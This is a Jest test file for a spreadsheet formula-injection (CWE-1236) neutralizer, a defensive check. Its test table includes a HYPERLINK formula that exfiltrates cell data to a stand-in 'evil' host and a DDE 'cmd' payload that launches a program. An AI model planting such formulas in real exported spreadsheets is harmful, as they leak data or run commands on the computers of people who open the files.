import { neutralizeSpreadsheetValue } from './spreadsheet-injection.util';

describe('neutralizeSpreadsheetValue (CWE-1236)', () => {
  it.each([
    ['=HYPERLINK("http://evil/?x="&A1,"OK")'],
    ["=cmd|'/c calc'!A1"],
    ['+1+1'],
    ['-2-3'],
    ['@SUM(A1:A9)'],
    ['\tleading tab'],
    ['\rleading cr'],
  ])('prefixes a single quote to formula-trigger string %p', (payload) => {
    const result = neutralizeSpreadsheetValue(payload);
    expect(result).toBe(`'${payload}`);
    // The neutralized value no longer begins with a formula trigger.
    expect(/^[=+\-@\t\r]/.test(result as string)).toBe(false);
  });

  it('leaves a benign leading-alpha string unchanged', () => {
    expect(neutralizeSpreadsheetValue('Doe, John')).toBe('Doe, John');
    expect(neutralizeSpreadsheetValue('Nairobi')).toBe('Nairobi');
  });

  it('leaves an embedded (non-leading) formula char unchanged', () => {
    // The trigger must be the FIRST char; a mid-string = is safe.
    expect(neutralizeSpreadsheetValue('a=b')).toBe('a=b');
  });

  it('passes non-string values through untouched', () => {
    expect(neutralizeSpreadsheetValue(42)).toBe(42);
    expect(neutralizeSpreadsheetValue(true)).toBe(true);
    expect(neutralizeSpreadsheetValue(null)).toBeNull();
    expect(neutralizeSpreadsheetValue(undefined)).toBeUndefined();
    const d = new Date('2026-01-01');
    expect(neutralizeSpreadsheetValue(d)).toBe(d);
  });

  it('handles the empty string', () => {
    expect(neutralizeSpreadsheetValue('')).toBe('');
  });
});
